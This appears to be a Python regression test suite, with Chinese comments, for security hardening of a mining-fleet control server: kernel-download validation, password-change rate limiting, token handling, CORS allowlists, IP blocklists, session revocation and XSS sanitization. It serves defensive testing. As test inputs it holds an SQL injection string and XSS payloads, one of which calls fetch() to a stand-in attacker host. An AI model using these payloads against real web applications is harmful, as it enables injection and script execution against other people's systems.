# -*- coding: utf-8 -*-
"""中控安全加固离线回归测试（零外网依赖、隔离临时目录）。

覆盖：
  1. /api/kernel_dl 非法内核名校验前置（400 且不写入 rigs 表）
  2. /api/kernel_dl 自动注册基础门禁（合法矿机名通过、注入名 403 且写 probe.log）
  3. /api/auth/change_password 未登录分支失败限流（连错 5 次后触发 429）
  4. X-Admin-Token 常量时间校验可用 + 启动日志不打印完整 token（仅尾 4 位）
  5. cors_origins 可配置（默认 '*'，配置白名单后按 Origin 放行并附带 Vary: Origin）
"""
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC_SERVER = os.path.join(ROOT, "server")


def _free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _http(base, method, path, headers=None, body=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    h = {"Content-Type": "application/json"}
    h.update(headers or {})
    req = urllib.request.Request(base + path, data=data, headers=h, method=method)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=15) as r:
            raw = r.read().decode("utf-8", "replace")
            try:
                parsed = json.loads(raw)
            except Exception:
                parsed = {"raw": raw[:200]}
            return r.status, dict(r.headers.items()), parsed
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        try:
            parsed = json.loads(raw)
        except Exception:
            parsed = {"raw": raw[:200]}
        return e.code, dict(e.headers.items()), parsed


def _start_server(work_dir, cfg):
    port = _free_port()
    os.makedirs(os.path.join(work_dir, "static"), exist_ok=True)
    shutil.copy2(os.path.join(SRC_SERVER, "server.py"), os.path.join(work_dir, "server.py"))
    for fn in os.listdir(os.path.join(SRC_SERVER, "static")):
        src = os.path.join(SRC_SERVER, "static", fn)
        if os.path.isfile(src):
            shutil.copy2(src, os.path.join(work_dir, "static", fn))
    cfg = dict(cfg)
    cfg["port"] = port
    with open(os.path.join(work_dir, "config.json"), "w", encoding="utf-8") as f:
        json.dump(cfg, f, ensure_ascii=False, indent=2)

    env = dict(os.environ)
    env.update({
        "ADMIN_USER": "admin",
        "ADMIN_PASSWORD": "InitialPassword123",
        "PORT": str(port),
        "NO_PROXY": "*",
        "no_proxy": "*",
    })
    for k in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
        env.pop(k, None)

    log_path = os.path.join(work_dir, "server.log")
    log_fp = open(log_path, "w", encoding="utf-8")
    proc = subprocess.Popen(
        [sys.executable, "-B", "server.py"],
        cwd=work_dir,
        env=env,
        stdout=log_fp,
        stderr=subprocess.STDOUT,
    )
    base = "http://127.0.0.1:%d" % port
    for _ in range(40):
        try:
            st, _h, _b = _http(base, "GET", "/api/health")
            if st == 200:
                return proc, log_fp, log_path, base
        except Exception:
            pass
        time.sleep(0.25)
    proc.terminate()
    log_fp.close()
    raise RuntimeError("server failed to start:\n" + open(log_path, encoding="utf-8", errors="replace").read()[-2000:])


def _stop_server(proc, log_fp):
    try:
        proc.terminate()
        proc.wait(timeout=5)
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass
    try:
        log_fp.close()
    except Exception:
        pass


def test_security_hardening():
    token = "adm_secfix_unit_token_9876"
    with tempfile.TemporaryDirectory(prefix="bapi_secfix_") as tmp:
        proc, log_fp, log_path, base = _start_server(tmp, {"admin_token": token})
        try:
            # 1. 非法内核名校验前置：400 且不写入 rigs
            st, _h, body = _http(
                base, "GET", "/api/kernel_dl?kernel=NOT_A_KERNEL&rig=secfix-badkernel",
                headers={"X-Rig-Token": "tok-bad-001"},
            )
            assert st == 400 and "unknown kernel" in str(body), (st, body)

            # 2. 注入矿机名被基础门禁 403 拦截
            inj = urllib.parse.quote("a' OR '1'='1")
            st, _h, body = _http(
                base, "GET", "/api/kernel_dl?kernel=srbminer&rig=" + inj,
                headers={"X-Rig-Token": "tok-inj-001"},
            )
            assert st == 403 and "注册被拒绝" in str(body), (st, body)

            # 3. 合法矿机名过基础门禁（即便离线环境无缓存下载 502，也不应被 403 拦下）
            st, _h, _body = _http(
                base, "GET", "/api/kernel_dl?kernel=srbminer&rig=secfix-normal",
                headers={"X-Rig-Token": "tok-normal-001"},
            )
            assert st != 403, st

            conn = sqlite3.connect(os.path.join(tmp, "data", "fleet.db"))
            try:
                names = [r[0] for r in conn.execute("SELECT name FROM rigs").fetchall()]
            finally:
                conn.close()
            assert "secfix-badkernel" not in names, names
            assert not any("OR '1'='1'" in n for n in names), names
            assert "secfix-normal" in names, names

            # 4. 未登录改密防爆破：前 5 次 401，第 6 次 429
            for i in range(6):
                st, _h, body = _http(
                    base, "POST", "/api/auth/change_password",
                    body={"username": "admin", "old_password": "wrong_%d" % i, "new_password": "NewPassword123"},
                )
                if i < 5:
                    assert st == 401, (i, st, body)
                else:
                    assert st == 429, (i, st, body)

            # 5. X-Admin-Token 校验 + 默认 CORS '*' + 启动日志脱敏
            st, hdrs, body = _http(base, "GET", "/api/auth/me", headers={"X-Admin-Token": token})
            assert st == 200 and body.get("ok"), (st, body)
            assert hdrs.get("Access-Control-Allow-Origin") == "*", hdrs

            st, _h, _b = _http(base, "GET", "/api/auth/me", headers={"X-Admin-Token": "wrong_token"})
            assert st == 401, st
        finally:
            _stop_server(proc, log_fp)

        log_txt = open(log_path, encoding="utf-8", errors="replace").read()
        assert token not in log_txt, "完整 admin_token 不应出现在启动日志中"
        assert token[-4:] in log_txt and "尾号" in log_txt, log_txt


def test_cors_allowlist():
    token = "adm_cors_unit_token_4321"
    with tempfile.TemporaryDirectory(prefix="bapi_cors_") as tmp:
        proc, log_fp, _log_path, base = _start_server(
            tmp,
            {"admin_token": token, "cors_origins": ["https://bapimine.click"]},
        )
        try:
            st, hdrs, _b = _http(
                base, "GET", "/api/health",
                headers={"Origin": "https://bapimine.click"},
            )
            assert st == 200, st
            assert hdrs.get("Access-Control-Allow-Origin") == "https://bapimine.click", hdrs
            assert "Origin" in (hdrs.get("Vary") or ""), hdrs

            st, hdrs, _b = _http(
                base, "GET", "/api/health",
                headers={"Origin": "https://evil.example"},
            )
            assert st == 200, st
            assert "Access-Control-Allow-Origin" not in hdrs, hdrs
        finally:
            _stop_server(proc, log_fp)


def test_antiflood_blacklist_and_rate_limit():
    token = "adm_antiflood_token_5678"
    # 1) 黑名单 IP 拦截（/api/report 与 /api/kernel_dl 均应 403 且不入库）
    with tempfile.TemporaryDirectory(prefix="bapi_bl_") as tmp:
        proc, log_fp, _log_path, base = _start_server(
            tmp,
            {"admin_token": token, "blocked_register_ips": ["127.0.0.1"]},
        )
        try:
            st, _h, body = _http(
                base, "POST", "/api/report",
                headers={"X-Rig-Token": "tok-bl-1"},
                body={"name": "bl-rig-1", "token": "tok-bl-1",
                      "client_version": "1.13.0.19",
                      "wallet": "prl1testwallet000000000000000000000000"},
            )
            assert body.get("ok") is False and "禁止注册" in str(body.get("error")), (st, body)

            st, _h, body = _http(
                base, "GET", "/api/kernel_dl?kernel=srbminer&rig=bl-rig-2",
                headers={"X-Rig-Token": "tok-bl-2"},
            )
            assert st == 403 and "禁止注册" in str(body), (st, body)

            conn = sqlite3.connect(os.path.join(tmp, "data", "fleet.db"))
            try:
                names = [r[0] for r in conn.execute("SELECT name FROM rigs").fetchall()]
            finally:
                conn.close()
            assert not names, names
            probe = open(os.path.join(tmp, "data", "probe.log"), encoding="utf-8").read()
            assert "黑名单" in probe, probe
        finally:
            _stop_server(proc, log_fp)

    # 2) 默认 5 分钟同 IP 上限 NEW_RIG_PER_5MIN = 3：第 4 台被拒绝且不入库
    with tempfile.TemporaryDirectory(prefix="bapi_rl_") as tmp:
        proc, log_fp, _log_path, base = _start_server(tmp, {"admin_token": token})
        try:
            for i in range(1, 5):
                st, _h, body = _http(
                    base, "POST", "/api/report",
                    headers={"X-Rig-Token": f"tok-rl-{i}"},
                    body={"name": f"rl-rig-{i}", "token": f"tok-rl-{i}",
                          "client_version": "1.13.0.19",
                          "wallet": "prl1testwallet000000000000000000000000"},
                )
                if i <= 3:
                    assert st == 200 and body.get("ok") is True, (i, st, body)
                else:
                    assert body.get("ok") is False and "过多" in str(body.get("error")), (i, st, body)
        finally:
            _stop_server(proc, log_fp)


def test_session_revocation_and_access_controls():
    token = "adm_secfix_sess_token_2468"
    # 1) 改密后销毁其他设备会话（保留当前 token）、关闭注册拦截、禁用 rig='*'
    with tempfile.TemporaryDirectory(prefix="bapi_sess_") as tmp:
        proc, log_fp, log_path, base = _start_server(
            tmp,
            {
                "admin_token": token,
                "allow_register": False,
                "allow_wildcard_command": False,
            },
        )
        try:
            # 1a. 关闭公开注册后禁止新用户注册
            st, _h, body = _http(
                base, "POST", "/api/auth/register",
                body={"username": "stranger99", "password": "Password123"},
            )
            assert st == 400 and "已关闭注册" in str(body), (st, body)

            # 1b. 完成预设 admin 首次强制改密，随后两台设备同时登录 admin
            st0, _h, d0 = _http(
                base, "POST", "/api/auth/change_password",
                body={
                    "username": "admin",
                    "old_password": "InitialPassword123",
                    "new_password": "SecPass1234",
                },
            )
            assert st0 == 200 and d0.get("ok"), (st0, d0)

            st, _h, d1 = _http(
                base, "POST", "/api/auth/login",
                body={"username": "admin", "password": "SecPass1234"},
            )
            st2, _h, d2 = _http(
                base, "POST", "/api/auth/login",
                body={"username": "admin", "password": "SecPass1234"},
            )
            assert st == 200 and st2 == 200, (st, st2)
            t1, t2 = d1["token"], d2["token"]
            assert t1 != t2

            # 设备 1 带 X-User-Token 自助改密 → 保留 t1、吊销 t2
            st, _h, d_chg = _http(
                base, "POST", "/api/auth/change_password",
                headers={"X-User-Token": t1},
                body={"old_password": "SecPass1234", "new_password": "RotatedPassword123"},
            )
            assert st == 200 and d_chg.get("ok"), (st, d_chg)

            st_me1, _h, _b1 = _http(base, "GET", "/api/auth/me", headers={"X-User-Token": t1})
            st_me2, _h, _b2 = _http(base, "GET", "/api/auth/me", headers={"X-User-Token": t2})
            assert st_me1 == 200, ("当前设备会话应保留", st_me1)
            assert st_me2 == 401, ("其他设备旧会话应被吊销", st_me2)

            # 无 token 分支改密 → 清理所有历史会话（包括 t1）
            st, _h, d_chg2 = _http(
                base, "POST", "/api/auth/change_password",
                body={
                    "username": "admin",
                    "old_password": "RotatedPassword123",
                    "new_password": "ThirdPassword123",
                },
            )
            assert st == 200 and d_chg2.get("ok"), (st, d_chg2)
            st_me1_after, _h, _b = _http(base, "GET", "/api/auth/me", headers={"X-User-Token": t1})
            assert st_me1_after == 401, ("无 token 改密后应清空全部会话", st_me1_after)

            # 1c. 注册一台测试矿机，验证 allow_wildcard_command=false 拦下 rig="*"，但允许指定矿机
            st, _h, rep = _http(
                base, "POST", "/api/report",
                headers={"X-Rig-Token": "tok-sec-1"},
                body={
                    "name": "sec-rig-1", "token": "tok-sec-1",
                    "client_version": "1.13.0.21",
                    "wallet": "prl1testwallet000000000000000000000000",
                },
            )
            assert st == 200 and rep.get("ok"), (st, rep)

            st, _h, b_wild = _http(
                base, "POST", "/api/command",
                headers={"X-Admin-Token": token},
                body={"rig": "*", "cmd": "set_pool", "arg": {"pool_url": "stratum+tcp://pool.pearlhash.xyz:9000"}},
            )
            assert st == 403 and "通配" in str(b_wild), (st, b_wild)

            st, _h, b_one = _http(
                base, "POST", "/api/command",
                headers={"X-Admin-Token": token},
                body={"rig": "sec-rig-1", "cmd": "set_pool", "arg": {"pool_url": "stratum+tcp://pool.pearlhash.xyz:9000"}},
            )
            assert st == 200 and b_one.get("ok"), (st, b_one)
        finally:
            _stop_server(proc, log_fp)

        log_txt = open(log_path, encoding="utf-8", errors="replace").read()
        assert token not in log_txt, "完整 admin_token 不应出现在日志中"
        assert "admin(via=admin) 已下发 set_pool -> sec-rig-1" in log_txt, log_txt


def test_xss_sanitization_csp_and_proxy_ip():
    token = "adm_xss_test_token_9876"
    with tempfile.TemporaryDirectory(prefix="bapi_xss_") as tmp:
        proc, log_fp, _log_path, base = _start_server(
            tmp,
            {"admin_token": token, "blocked_register_ips": ["203.0.113.99"]},
        )
        try:
            # 1) 拒绝含 HTML/JS 元字符的矿机名
            st, _h, b_bad = _http(
                base, "POST", "/api/report",
                headers={"X-Rig-Token": "tok-bad-name"},
                body={"name": "<img src=x onerror=alert(1)>", "token": "tok-bad-name",
                      "client_version": "1.13.0.22", "wallet": "prl1testwallet000000000000000000000000"},
            )
            assert b_bad.get("ok") is False and "非法" in str(b_bad.get("error")), (st, b_bad)

            # 2) gpus[0].index / model / hostname 注入 XSS 载荷 -> 服务端强类型清洗
            xss_payload = '<img src=x onerror="fetch(\'https://evil.example\')">'
            st, _h, rep = _http(
                base, "POST", "/api/report",
                headers={"X-Rig-Token": "tok-xss-1"},
                body={
                    "name": "xss-rig-1", "token": "tok-xss-1",
                    "client_version": "1.13.0.22",
                    "hostname": xss_payload,
                    "wallet": "prl1testwallet000000000000000000000000",
                    "gpus": [{"index": xss_payload, "model": f"RTX 4090 {xss_payload}",
                              "temp": "nan", "fan": 50, "power": 200}],
                    "miners": [{"type": "srbminer", "alive": True, "ths": "inf",
                                "accepted": 1, "rejected": 0, "pool": "pool.pearlhash.xyz:9000"}],
                },
            )
            assert st == 200 and rep.get("ok"), (st, rep)

            st_fl, _h, fl = _http(base, "GET", "/api/fleet", headers={"X-Admin-Token": token})
            assert st_fl == 200
            rig = next(r for r in fl["rigs"] if r["name"] == "xss-rig-1")
            g0 = rig["snapshot"]["gpus"][0]
            assert isinstance(g0["index"], int) and g0["index"] == 0, g0
            assert "<img" not in g0["model"] and "<img" not in rig["snapshot"]["hostname"], rig["snapshot"]
            assert g0["temp"] == 0.0 and rig["snapshot"]["ths"] == 0.0, rig["snapshot"]

            # 3) HTML 安全响应头与 CSP 阻断外发
            st_html, hdrs, _b = _http(base, "GET", "/group")
            assert st_html == 200, st_html
            csp = hdrs.get("Content-Security-Policy") or ""
            assert "connect-src 'self'" in csp and "img-src 'self'" in csp, hdrs
            assert hdrs.get("X-Content-Type-Options") == "nosniff", hdrs
            assert hdrs.get("X-Frame-Options") == "SAMEORIGIN", hdrs

            # 4) 信任本机反代 X-Real-IP（黑名单 IP 通过本机反代仍被拦）
            st_bl, _h, b_bl = _http(
                base, "POST", "/api/report",
                headers={"X-Rig-Token": "tok-xff-1", "X-Real-IP": "203.0.113.99"},
                body={"name": "xff-rig-1", "token": "tok-xff-1",
                      "client_version": "1.13.0.22",
                      "wallet": "prl1testwallet000000000000000000000000"},
            )
            assert b_bl.get("ok") is False and "禁止注册" in str(b_bl.get("error")), (st_bl, b_bl)

            # 5) 静态页面不再裸插 g.index
            html_src = open(os.path.join(ROOT, "server", "static", "index.html"), encoding="utf-8").read()
            assert "#${esc(g.index)}" in html_src and "#${g.index}" not in html_src
        finally:
            _stop_server(proc, log_fp)


if __name__ == "__main__":
    test_security_hardening()
    print("[PASS] test_security_hardening")
    test_cors_allowlist()
    print("[PASS] test_cors_allowlist")
    test_antiflood_blacklist_and_rate_limit()
    print("[PASS] test_antiflood_blacklist_and_rate_limit")
    test_session_revocation_and_access_controls()
    print("[PASS] test_session_revocation_and_access_controls")
    test_xss_sanitization_csp_and_proxy_ip()
    print("[PASS] test_xss_sanitization_csp_and_proxy_ip")
    print("ALL SECURITY TESTS PASSED")
